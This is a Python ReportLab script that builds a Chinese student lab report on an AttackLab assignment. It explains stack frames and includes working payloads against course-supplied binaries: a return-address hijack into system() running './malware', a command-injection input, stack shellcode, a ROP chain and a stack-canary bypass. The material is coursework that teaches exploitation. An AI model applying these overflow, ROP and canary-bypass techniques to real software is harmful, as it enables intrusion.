#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Build the Lab3 AttackLab PDF report (plain style)."""
import os
from xml.sax.saxutils import escape as xesc

from PIL import Image as PILImage
from reportlab.lib import colors
from reportlab.lib.enums import TA_CENTER, TA_LEFT
from reportlab.lib.pagesizes import A4
from reportlab.lib.styles import ParagraphStyle
from reportlab.lib.units import cm
from reportlab.pdfbase import pdfmetrics
from reportlab.pdfbase.ttfonts import TTFont
from reportlab.platypus import (BaseDocTemplate, Frame, PageTemplate, Paragraph,
                                Spacer, PageBreak, Image as RLImage,
                                XPreformatted, Table, TableStyle, KeepTogether)

# ---------------------------------------------------------------- fonts
pdfmetrics.registerFont(TTFont("SimHei", "/mnt/c/Windows/Fonts/simhei.ttf"))
pdfmetrics.registerFont(TTFont("HeiB", "/mnt/c/Windows/Fonts/msyhbd.ttc", subfontIndex=0))
pdfmetrics.registerFont(TTFont("Mono", "/usr/share/fonts/truetype/dejavu/DejaVuSansMono.ttf"))
pdfmetrics.registerFont(TTFont("MonoB", "/usr/share/fonts/truetype/dejavu/DejaVuSansMono-Bold.ttf"))
pdfmetrics.registerFont(TTFont("NSimSun", "/mnt/c/Windows/Fonts/simsun.ttc", subfontIndex=1))
pdfmetrics.registerFont(TTFont("DejaVuSans", "/usr/share/fonts/truetype/dejavu/DejaVuSans.ttf"))
pdfmetrics.registerFontFamily("SimHei", normal="SimHei", bold="HeiB", italic="SimHei", boldItalic="HeiB")
pdfmetrics.registerFontFamily("Mono", normal="Mono", bold="MonoB", italic="Mono", boldItalic="MonoB")

BASE = os.path.dirname(os.path.abspath(__file__))
PNG = os.path.join(BASE, "figures")
OUT = os.path.join(os.path.dirname(BASE), "Lab3_AttackLab_Report.pdf")
CONTENT_W = A4[0] - 2 * 54

INK = colors.HexColor("#1A1A1A")
GREY = colors.HexColor("#333333")
MUTED = colors.HexColor("#5F5F5F")

# ---------------------------------------------------------------- styles
BODY = ParagraphStyle("Body", fontName="SimHei", fontSize=10.5, leading=17.5,
                      alignment=TA_LEFT, firstLineIndent=21, spaceAfter=5)
BODY_NI = ParagraphStyle("BodyNI", parent=BODY, firstLineIndent=0)
BULLET = ParagraphStyle("Bullet", parent=BODY, firstLineIndent=-12, leftIndent=18,
                        spaceAfter=2)
H1 = ParagraphStyle("H1", fontName="HeiB", fontSize=15, leading=22,
                    textColor=INK, spaceBefore=15, spaceAfter=7,
                    keepWithNext=True)
H2 = ParagraphStyle("H2", fontName="HeiB", fontSize=11.5, leading=17,
                    textColor=GREY, spaceBefore=10, spaceAfter=4,
                    keepWithNext=True)
CODE = ParagraphStyle("Code", fontName="NSimSun", fontSize=8.8, leading=11.5,
                      backColor=colors.HexColor("#F6F6F6"),
                      borderColor=colors.HexColor("#E3E3E3"),
                      borderWidth=0.4, borderPadding=6, leftIndent=4,
                      spaceBefore=3, spaceAfter=8)
CAPTION = ParagraphStyle("Caption", fontName="SimHei", fontSize=9, leading=13,
                         alignment=TA_CENTER, textColor=MUTED, spaceAfter=12)
COVER_T = ParagraphStyle("CoverT", fontName="HeiB", fontSize=26, leading=34,
                         alignment=TA_CENTER, textColor=INK)
COVER_S = ParagraphStyle("CoverS", fontName="SimHei", fontSize=12.5, leading=21,
                         alignment=TA_CENTER, textColor=MUTED)
COVER_I = ParagraphStyle("CoverI", fontName="SimHei", fontSize=11, leading=25,
                         alignment=TA_CENTER)


def ic(s):
    return '<font name="Mono" size="8.9" color="#333333">%s</font>' % xesc(s)


def code(s):
    return KeepTogether([XPreformatted(xesc(s.strip("\n")), CODE)])


def fig(name, caption):
    path = os.path.join(PNG, name)
    iw, ih = PILImage.open(path).size
    w = CONTENT_W * 0.85
    h = w * ih / iw
    img = RLImage(path, width=w, height=h)
    img.hAlign = "CENTER"
    return KeepTogether([img, Spacer(1, 4), Paragraph(caption, CAPTION)])


def tbl(data, widths, header=True):
    t = Table(data, colWidths=widths, repeatRows=1 if header else 0)
    st = [
        ("FONTNAME", (0, 0), (-1, -1), "SimHei"),
        ("FONTSIZE", (0, 0), (-1, -1), 9.2),
        ("LEADING", (0, 0), (-1, -1), 13),
        ("GRID", (0, 0), (-1, -1), 0.4, colors.HexColor("#C9C9C9")),
        ("VALIGN", (0, 0), (-1, -1), "MIDDLE"),
        ("TOPPADDING", (0, 0), (-1, -1), 3),
        ("BOTTOMPADDING", (0, 0), (-1, -1), 3),
    ]
    if header:
        st += [("BACKGROUND", (0, 0), (-1, 0), colors.HexColor("#EDEDED")),
               ("FONTNAME", (0, 0), (-1, 0), "HeiB")]
    t.setStyle(TableStyle(st))
    return t


def on_page(canvas, doc):
    if doc.page == 1:
        return
    canvas.saveState()
    canvas.setFont("SimHei", 8.5)
    canvas.setFillColor(colors.HexColor("#777777"))
    canvas.drawCentredString(A4[0] / 2, 30, "Lab3 AttackLab 实验报告    ·    第 %d 页" % doc.page)
    canvas.restoreState()


doc = BaseDocTemplate(OUT, pagesize=A4, leftMargin=54, rightMargin=54,
                      topMargin=54, bottomMargin=54,
                      title="Lab3 AttackLab 实验报告", author="刘竟月")
frame = Frame(doc.leftMargin, doc.bottomMargin, doc.width, doc.height, id="normal")
doc.addPageTemplates([PageTemplate(id="main", frames=[frame], onPage=on_page)])

story = []

# ---------------------------------------------------------------- cover
story.append(Spacer(1, 3.6 * cm))
story.append(Paragraph("Lab3 AttackLab 实验报告", COVER_T))
story.append(Spacer(1, 0.4 * cm))
story.append(Paragraph("缓冲区溢出、栈空间执行、ROP 与 Canary", COVER_S))
story.append(Spacer(1, 1.6 * cm))
story.append(Paragraph("姓名：刘竟月", COVER_I))
story.append(Paragraph("学号：25300680161", COVER_I))
story.append(Paragraph("日期：2026 年 11 月 25 日", COVER_I))
story.append(Spacer(1, 4.4 * cm))
story.append(Paragraph("实验仓库：lab3-attacklab", COVER_S))
story.append(Paragraph("目标程序：attack/dark-calc、attack/dark-calc-nx、attack/dark-log", COVER_S))
story.append(PageBreak())

# ---------------------------------------------------------------- 1
story.append(Paragraph("一、实验环境", H1))
story.append(Paragraph(
    "实验在 WSL2 的 Ubuntu 上完成，用 binutils（" + ic("objdump") + "、" + ic("readelf") +
    "、" + ic("nm") + "）、GDB（带 GEF 插件）和 Python 3 做反汇编、调试和 payload 构造。"
    "三个目标程序由仓库提供，没有改动；" + ic("readelf -h") + " 显示它们都是非 PIE 的 " +
    ic("EXEC") + " 文件，代码段地址固定。三个程序的防护和栈的情况如下：", BODY))
story.append(tbl([
    ["程序", "非 PIE", "栈可执行", "ASLR", "Canary", "说明"],
    ["dark-calc", "是", "是（自建假栈）", "假栈固定", "否", "init_fixed_stack 创建固定可执行栈"],
    ["dark-calc-nx", "是", "否（NX）", "是", "否", "真实栈，需 ROP"],
    ["dark-log", "是", "否（NX）", "是", "是", "真实栈，需绕过 Canary"],
], [2.9 * cm, 1.4 * cm, 2.5 * cm, 2.0 * cm, 1.5 * cm, 5.8 * cm]))
story.append(Spacer(1, 6))

# ---------------------------------------------------------------- 2
story.append(Paragraph("二、程序的调用栈", H1))
story.append(Paragraph("2.1 观察 input 的栈帧", H2))
story.append(Paragraph(
    "在 " + ic("attack/") + " 目录下运行 " + ic("gdb ./dark-calc") + "，用 " + ic("b input") +
    " 下断点，断在 " + ic("0x40197f") + "，和手册给出的地址一致。" + ic("bt") + " 的结果是 " +
    ic("#0 input") + " 和 " + ic("#1 main") + "，说明 input 由 main 直接调用；符号表和反汇编里"
    "还能看到 main 是由 " + ic("__wrap_main") + " 调用的，再往上才是 C 运行时的启动代码。"
    "运行后观察调用栈、寄存器和栈内容，如图 1 所示。", BODY))
story.append(Paragraph(
    "断点停在 " + ic("0x40197f") + "，也就是 " + ic("input+8") + "，它前面的三条指令是函数序言：", BODY))
story.append(code("""
401977: push %rbp
401978: mov  %rsp,%rbp
40197b: sub  $0x10,%rsp
"""))
story.append(Paragraph(
    ic("push %rbp") + " 把 main 的 rbp 压栈，" + ic("mov %rsp,%rbp") + " 建立 input 自己的帧，" +
    ic("sub $0x10,%rsp") + " 给 " + ic("char expression[16]") + " 分配 16 字节。此时 " +
    ic("$rbp = 0x721000800fe0") + "，它指向的内存里是 " + ic("0x721000800ff0") + "，即 main 的 "
    "rbp；这个值来自 main 序言的 " + ic("mov %rsp,%rbp") + "，由 input 的 " + ic("push %rbp") +
    " 写进栈里。再往上，main 的 rbp 是 " + ic("__wrap_main") + " 切到固定栈顶并 " + ic("call main") +
    " 之后形成的。", BODY))
story.append(Paragraph(
    ic("$rbp+8") + " 处存的是 " + ic("0x401ad1") + "，即 " + ic("main+0xe") + "。图 1 的 " +
    ic("disas main") + " 显示 main 在 " + ic("0x401acc") + " 执行 " + ic("call 0x401977 <input>") +
    "，而 " + ic("0x401ad1") + " 正是这条 call 的下一条指令（" + ic("mov $0x0,%eax") + "），"
    "也就是 input 的返回地址。", BODY))

story.append(Paragraph("2.2 call、prologue、leave 与 ret", H2))
story.append(Paragraph(
    "这个返回地址不是 input 自己写进去的，而是 main 的 " + ic("call 0x401977 <input>") + "（" +
    ic("0x401acc") + "）在跳转前压栈的。" + ic("call") + " 会先压入下一条指令的地址。在 " +
    ic("b *0x401acc") + " 处用 " + ic("si") + " 单步执行可以看到：执行 call 前 rsp 指向 main 的栈顶 " +
    ic("0x721000800ff0") + "；执行后 rsp 减 8 变成 " + ic("0x721000800fe8") + "，栈顶是 " +
    ic("0x401ad1") + "，随后进入 input 的序言（图 2）。", BODY))
story.append(fig("shot1_input.png", "图 1　在 input 断点处的调用栈、寄存器、栈内容与 main 反汇编"))
story.append(fig("shot2_call.png", "图 2　单步执行 call input 前后的 rsp 与栈顶"))
story.append(Paragraph("结合上面的观察，几条指令的分工是：", BODY_NI))
story.append(Paragraph('<font name="DejaVuSans">•</font> ' + ic("call") + "：把返回地址压栈，跳到被调函数；", BULLET))
story.append(Paragraph('<font name="DejaVuSans">•</font> prologue：用 ' + ic("push %rbp") +
                       " 保存调用者的 rbp，用 " + ic("mov %rsp,%rbp") + " 建立当前帧，用 " +
                       ic("sub %rsp,N") + " 给局部变量分配空间；", BULLET))
story.append(Paragraph('<font name="DejaVuSans">•</font> ' + ic("leave") + "：等价于 " +
                       ic("mov %rsp,%rbp; pop %rbp") + "，释放当前帧并恢复调用者的 rbp；", BULLET))
story.append(Paragraph('<font name="DejaVuSans">•</font> ' + ic("ret") + "：从栈顶弹出返回地址到 rip，控制流回到调用者。", BULLET))
story.append(Paragraph(
    "具体到 input：" + ic("call") + " 把 " + ic("0x401ad1") + " 写进 " + ic("[$rbp+8]") +
    "；序言把 main 的 rbp 写进 " + ic("[$rbp]") + "，并把 rsp 下移 0x10 给 expression；" +
    ic("leave") + " 把 rsp 拉回 rbp、恢复 main 的 rbp；" + ic("ret") + " 弹出 " + ic("0x401ad1") +
    " 回到 main。", BODY))

story.append(Paragraph("2.3 缓冲区溢出测试", H2))
story.append(Paragraph(
    "expression 只有 16 字节，" + ic("gets") + " 又不检查长度，还会在末尾补一个 " + ic("\\0") +
    "。所以输入 20 和 32 个字符时，实际写入的字节数分别是 21 和 33。", BODY))
story.append(Paragraph(
    "输入 20 个字符时程序不崩溃：21 字节只盖住 saved rbp 的前 5 个字节，返回地址完好，程序继续"
    "执行，EOF 后打印 " + ic("42_is_The_Answer") + " 退出。终端里先出现的 " + ic("0") + " 是因为 " +
    ic("AAAAAAAAAAAAAAA") + " 被 bash 当成未定义变量，算术展开为 0（图 3）。", BODY))
story.append(fig("shot4_run20.png", "图 3　输入 20 个字符时的程序输出"))
story.append(Paragraph(
    "输入 32 个字符时发生 Segmentation Fault。33 字节把 saved rbp（第 16–23 字节）和返回地址"
    "（第 24–31 字节）全部覆盖，返回地址变成 " + ic("0x4141414141414141") + "，" + ic("ret") +
    " 跳到非法地址（图 4）。", BODY))
story.append(fig("shot4_run32.png", "图 4　输入 32 个字符导致 Segmentation Fault"))
story.append(Paragraph(
    "用 GDB 在 " + ic("gets") + " 返回处（" + ic("b *0x40199f") + "）观察，超出的数据从 expression "
    "开始向高地址连续覆盖（图 5）。此时的栈帧布局是：", BODY))
story.append(code("""
rbp-0x10 ~ rbp-0x01 : expression[16]
rbp      ~ rbp+0x07 : saved rbp
rbp+0x08 ~ rbp+0x0f : return address
"""))
story.append(fig("shot3_overflow.png", "图 5　32 字符输入后 gets 返回时的栈内容"))
story.append(Paragraph(
    "所以缓冲区起点到返回地址的偏移是 16 + 8 = 24 字节。" + ic("MAXLEN+1") + " 里的 " + ic("+1") +
    " 是给结尾的 " + ic("\\0") + " 留的：C 字符串以 " + ic("\\0") + " 结束，15 个有效字符需要 16 字节空间。", BODY))

# ---------------------------------------------------------------- 3
story.append(Paragraph("三、利用缓冲区漏洞执行 ./malware", H1))
story.append(Paragraph(
    "返回地址在缓冲区起点后 24 字节。input 里先执行 " + ic("strcpy(command_buf, expression)") +
    "，把输入复制到全局变量 command_buf（" + ic("0x6030d0") + "），之后 eval 会把它交给 system。"
    "这里不必让 eval 正常执行，直接把 input 的返回地址改成 eval 中调用 system 的位置即可。"
    "eval 的相关反汇编为：", BODY))
story.append(code("""
401a6b: mov $0x6030d0,%edi      # rdi = command_buf
401a70: call system@plt
"""))
story.append(Paragraph(
    "把返回地址设成 " + ic("0x401a6b") + "，程序返回后就会执行 " + ic("system(command_buf)") +
    "，而 command_buf 里就是我们的输入。payload 如下：", BODY))
story.append(code("""
import sys, struct
p64 = lambda x: struct.pack("<Q", x)
payload  = b"./malware;#"
payload += b"A" * (24 - len(payload))
payload += p64(0x401a6b)
sys.stdout.buffer.write(payload)
"""))
story.append(Paragraph(
    "前 24 字节盖住 expression 和 saved rbp，最后 8 字节盖住返回地址。命令部分写 " +
    ic("./malware;") + "，后面的 " + ic("#") + " 是 shell 注释，把填充用的 A 和返回地址的高字节"
    "一起注释掉，免得被当成参数。" + ic("strcpy") + " 遇到返回地址里的第一个 " + ic("\\0") +
    " 就停，所以 command_buf 里最终是 " + ic("./malware;#...") + "。" + ic("system") + " 通过 " +
    ic("/bin/sh -c") + " 运行 " + ic("./malware") + "，malware 向上查找父进程时能找到 " +
    ic("dark-calc") + "，于是打印成功信息（图 6）。", BODY))
story.append(fig("shot6_task1.png", "图 6　Task 1 成功执行 ./malware 并触发炸弹"))
story.append(Paragraph(
    "手册还提到有不走栈溢出的办法。试过输入 " + ic("1));./malware;#") + "（15 个字符），eval "
    "拼出的命令是 " + ic("echo $((1));./malware;#))") + "，" + ic("#") + " 把末尾的 " + ic("))") +
    " 注释掉，shell 会先执行 " + ic("echo $((1))") + " 再执行 " + ic("./malware") + "，同样能触发"
    "炸弹。不过题目要求提交的 payload 必须利用栈溢出，所以 payload.py 用的是上面的返回地址劫持方案。", BODY))

# ---------------------------------------------------------------- 4
story.append(Paragraph("四、main 函数的机器码", H1))
story.append(Paragraph("用 " + ic("objdump -d attack/dark-calc") + " 查看 main，前三行汇编是：", BODY))
story.append(code("""
401ac3: 55                    push %rbp
401ac4: 48 89 e5              mov  %rsp,%rbp
401ac7: b8 00 00 00 00        mov  $0x0,%eax
401acc: e8 a6 fe ff ff        call 0x401977 <input>
"""))
story.append(Paragraph("对应的机器码：", BODY_NI))
story.append(tbl([
    ["汇编指令", "机器码", "字节数"],
    ["push %rbp", "55", "1"],
    ["mov %rsp,%rbp", "48 89 e5", "3"],
    ["mov $0x0,%eax", "b8 00 00 00 00", "5"],
], [6.0 * cm, 6.0 * cm, 2.5 * cm]))
story.append(Spacer(1, 6))
story.append(Paragraph(
    "指令按地址从小到大连续存放，每条指令占一段连续区间，立即数按小端序存放：", BODY))
story.append(code("""
0x401ac3            : 55
0x401ac4 ~ 0x401ac6 : 48 89 e5
0x401ac7 ~ 0x401acb : b8 00 00 00 00
0x401acc onward     : e8 a6 fe ff ff  (call input)
"""))
story.append(Paragraph(
    "在 GDB 里 " + ic("x/8xb 0x401ac3") + " 能看到这段字节；在 " + ic("0x401ac3") + " 下断点后"
    "反复 " + ic("si") + "，rip 依次变为 " + ic("0x401ac3 → 0x401ac4 → 0x401ac7 → 0x401acc") +
    "，和指令长度一一对应（图 7）。", BODY))
story.append(fig("shot5_mainbytes.png", "图 7　main 前三条指令的机器码与 rip 单步变化"))

# ---------------------------------------------------------------- 5
story.append(Paragraph("五、栈空间执行", H1))
story.append(Paragraph("5.1 dark-calc 的固定可执行栈", H2))
story.append(Paragraph(
    "dark-calc 的符号表里有 " + ic("init_fixed_stack") + " 和 " + ic("__wrap_main") + "。" +
    ic("init_fixed_stack") + " 用 " + ic("mmap") + " 在固定地址 " + ic("0x721000000000") + " 映射 " +
    ic("0x802000") + " 字节，权限为 " + ic("PROT_READ|PROT_WRITE|PROT_EXEC") + "（0x7），"
    "首尾各一页设成 " + ic("PROT_NONE") + " 当保护页，最后把 " + ic("fixed_stack_top") + " 设为 " +
    ic("0x721000801000") + "。" + ic("__wrap_main") + " 把 rsp 切到 fixed_stack_top 再 " +
    ic("call main") + "（图 8）。", BODY))
story.append(fig("shot11_fixedstack.png", "图 8　init_fixed_stack 与 __wrap_main：固定地址的可执行假栈"))
story.append(Paragraph(
    "所以 dark-calc 的 main/input 用的不是真实栈，而是一块地址固定、可读可写可执行的内存；"
    "expression 的地址恒为 " + ic("0x721000800fd0") + "，不受 ASLR 影响，也就是手册说的"
    "“故意营造出来的假象”。", BODY))
story.append(Paragraph("5.2 构造 shellcode", H2))
story.append(Paragraph("目标是以参数 4 调用没用到的 " + ic("grade_eval") + "（" + ic("0x401a87") + "）：", BODY))
story.append(code("""
mov edi, 4          # bf 04 00 00 00
mov eax, 0x401a87   # b8 87 1a 40 00   (grade_eval)
call rax            # ff d0
"""))
story.append(Paragraph(
    "grade_eval 离栈地址太远，" + ic("call rel32") + " 的 32 位相对位移放不下，所以改用 " +
    ic("mov eax, imm32; call rax") + "。shellcode 共 12 字节，放在缓冲区开头，返回地址指回 " +
    ic("0x721000800fd0") + "。这里用 " + ic("call") + " 而不是 " + ic("jmp") + "，进入 " +
    ic("grade_eval") + " 时 rsp 满足 SysV 的 16 字节对齐，printf 不会因此崩溃。payload：", BODY))
story.append(code("""
import sys, struct
p64 = lambda x: struct.pack("<Q", x)
sc = bytes.fromhex("bf04000000b8871a4000ffd0")
payload  = sc + b"A" * (24 - len(sc))
payload += p64(0x721000800fd0)
sys.stdout.buffer.write(payload)
"""))
story.append(Paragraph("运行后输出 " + ic("Hope A will be your grade!") + "（图 9）。", BODY))
story.append(fig("shot7_task2.png", "图 9　Task 2 在固定可执行栈上运行 shellcode"))

# ---------------------------------------------------------------- 6
story.append(Paragraph("六、ASLR 观察", H1))
story.append(Paragraph(
    "编译并多次运行 " + ic("aslr.c") + "，三次输出的局部变量地址都不同，例如 " + ic("0x7fff...") +
    "、" + ic("0x7ffd...") + "、" + ic("0x7ffc...") + "。" + ic("/proc/sys/kernel/randomize_va_space") +
    " 的值是 2，说明系统开了完整的地址空间随机化（图 10）。", BODY))
story.append(fig("shot10_aslr.png", "图 10　ASLR 使每次运行的栈地址都不同"))
story.append(Paragraph(
    "栈、堆和共享库的基址在每次执行时都会随 ASLR 随机变化，攻击者没法把某次调试得到的绝对地址"
    "写死到 payload 里。dark-calc 是例外：它自己用 " + ic("mmap") + " 在固定地址建了假栈，绕过了 ASLR。"
    "这也是 Task 2 可以硬编码 " + ic("0x721000800fd0") + "、而 Task 3 必须改用 ROP 的原因。", BODY))

# ---------------------------------------------------------------- 7
story.append(Paragraph("七、ROP", H1))
story.append(Paragraph(
    "dark-calc-nx 是非 PIE，代码段地址固定，但栈不可执行、栈地址随机，所以不能像 Task 2 那样"
    "把 shellcode 放到栈上执行。办法是用代码段里现成的指令片段（gadget）拼出调用 " +
    ic("grade_eval(4)") + " 的 ROP 链。", BODY))
story.append(Paragraph("在 " + ic("objdump -d attack/dark-calc-nx") + " 里，" + ic("__libc_csu_init") + " 末尾有：", BODY))
story.append(code("""
401a32: 41 5f    pop %r15
401a34: c3       ret
"""))
story.append(Paragraph(
    "从 " + ic("41 5f") + " 的第二个字节 " + ic("5f") + " 开始解码，可以得到 " + ic("0x401a33") +
    " 处的 " + ic("pop rdi; ret") + "；" + ic("0x401a34") + " 处是一条单独的 " + ic("ret") +
    "。这落在手册给出的 " + ic("0x4019d0–0x401ae3") + " 范围内。ROP 链为：", BODY))
story.append(code("""
padding(24) | pop rdi; ret | 4 | ret | grade_eval(0x401978)
"""))
story.append(Paragraph(
    "前面的 " + ic("ret") + " 用来对齐栈。从 input 的 " + ic("ret") + " 返回时 rsp 是 16 字节对齐的；"
    "直接进入 grade_eval 的话，入口的 rsp 会对齐到 0，而 SysV ABI 要求函数入口 " +
    ic("rsp % 16 == 8") + "（call 会压入 8 字节返回地址），printf 内部的 " + ic("movaps") +
    " 可能因此崩溃。多放一个 " + ic("ret") + " 把 rsp 再抬高 8 字节就行。payload：", BODY))
story.append(code("""
import sys, struct
p64 = lambda x: struct.pack("<Q", x)
POP_RDI, RET, GRADE = 0x401a33, 0x401a34, 0x401978
payload  = b"A" * 24
payload += p64(POP_RDI) + p64(4) + p64(RET) + p64(GRADE)
sys.stdout.buffer.write(payload)
"""))
story.append(Paragraph("运行后输出 " + ic("Hope A will be your grade!") + "（图 11）。", BODY))
story.append(fig("shot8_task3.png", "图 11　Task 3 在 dark-calc-nx 上执行 ROP 链"))

# ---------------------------------------------------------------- 8
story.append(Paragraph("八、绕过 Canary", H1))
story.append(Paragraph(
    "dark-log 的 input 栈帧里，结构体 " + ic("struct log_frame") + " 的布局为：", BODY))
story.append(code("""
rbp-0x120 ~ rbp-0xa1 : expression[128]
rbp-0xa0  ~ rbp-0x21 : logMsg[128]
rbp-0x20  ~ rbp-0x1d : len
rbp-0x08  ~ rbp-0x01 : canary
rbp+0x08             : return address
"""))
story.append(Paragraph(
    ic("gets(f.expression)") + " 没有长度限制，能一路写穿 expression 和 logMsg，写到 len"
    "（离 expression 起点 0x100 = 256 字节），但离 canary（起点后 0x118 = 280 字节）还差 24 字节。"
    "所以直接写返回地址会先破坏 canary，触发 " + ic("__stack_chk_fail") + "。", BODY))
story.append(Paragraph(
    "突破口在 " + ic("memcpy(f.logMsg + f.len, f.expression, 128)") + "：" + ic("f.len") +
    " 能被 " + ic("gets") + " 覆盖，memcpy 的目标地址就是可控的。logMsg 在 " + ic("rbp-0xa0") +
    "，令 " + ic("f.len = 0xa8 = 168") + "，则 " + ic("logMsg + 168 = rbp+8") + "，memcpy 从返回"
    "地址开始写，完全跳过 canary。canary 没被动过，函数返回时校验通过，但返回地址已经被 "
    "expression 的前 8 字节盖掉。payload：", BODY))
story.append(code("""
import sys, struct
p64 = lambda x: struct.pack("<Q", x)
p32 = lambda x: struct.pack("<I", x)
POP_RDI, RET, GRADE = 0x4018a3, 0x4018a4, 0x401677
chain  = p64(POP_RDI) + p64(4) + p64(RET) + p64(GRADE)
payload  = chain + b"A" * (128 - len(chain))   # expression
payload += b"B" * 128                          # logMsg
payload += p32(168)                            # len
sys.stdout.buffer.write(payload)
"""))
story.append(Paragraph("运行后输出 " + ic("Hope A will be your grade!") + "（图 12）。", BODY))
story.append(fig("shot9_task4.png", "图 12　Task 4 绕过 Canary 改写返回地址"))
story.append(Paragraph(
    "思考题要求说明怎么重排局部变量才能让这种攻击失效。关键有两点。其一，" + ic("gets") +
    " 的溢出方向是从低地址往高地址，只要把 len 这类用作偏移或长度的标量放到缓冲区低地址一侧，"
    "溢出就够不着它；其二，把 canary 紧挨着可溢出的数组放，任何往 len 或返回地址写的溢出都会先"
    "踩到 canary。现代编译器在 " + ic("-fstack-protector-strong") + " 下通常就把数组放在栈帧最高"
    "地址、紧邻 canary，正是这个思路；这道题用结构体固定了字段顺序，抵消了编译器的重排，才留下"
    "利用空间。", BODY))

# ---------------------------------------------------------------- 9
story.append(Paragraph("九、总结", H1))
story.append(Paragraph(
    "这次实验从调用栈的建立与销毁入手，看清了 " + ic("call") + "、prologue、" + ic("leave") +
    "、" + ic("ret") + " 如何配合维护栈帧，然后完成了四种利用：", BODY))
story.append(Paragraph("1. 覆盖返回地址，跳进程序里已有的 " + ic("system(command_buf)") + "；", BULLET))
story.append(Paragraph("2. 利用 dark-calc 固定且可执行的假栈，执行栈上的 shellcode 调用 " + ic("grade_eval") + "；", BULLET))
story.append(Paragraph("3. 在 NX + ASLR 的 dark-calc-nx 上用 ROP 拼出 " + ic("grade_eval(4)") + " 的调用；", BULLET))
story.append(Paragraph("4. 用 " + ic("f.len") + " 控制 memcpy 的目标地址，绕过 canary 改写返回地址。", BULLET))
story.append(Paragraph(
    "四种利用对应三种防护：栈不可执行让栈上执行失效，ASLR 让硬编码地址失效，Canary 让连续"
    "溢出写返回地址失效。单层防护都有绕法，组合起来才明显提高攻击成本。dark-calc 的固定可执行"
    "栈是教学用的例外，真实系统里不该出现。", BODY))

# ---------------------------------------------------------------- appendix
story.append(PageBreak())
story.append(Paragraph("附录：payload 脚本", H1))
story.append(Paragraph("以下脚本与仓库根目录中的四个文件一致，均已在本地实测通过。", BODY))
for title, fname in [("payload.py（Task 1）", "payload.py"),
                     ("payload_dark.py（Task 2）", "payload_dark.py"),
                     ("payload_rop.py（Task 3）", "payload_rop.py"),
                     ("payload_canary.py（Task 4）", "payload_canary.py")]:
    with open(os.path.join(os.path.dirname(BASE), fname), encoding="utf-8") as f:
        block = XPreformatted(xesc(f.read().strip("\n")), CODE)
    story.append(KeepTogether([Paragraph(title, H2), block]))

doc.build(story)
print("wrote", OUT)
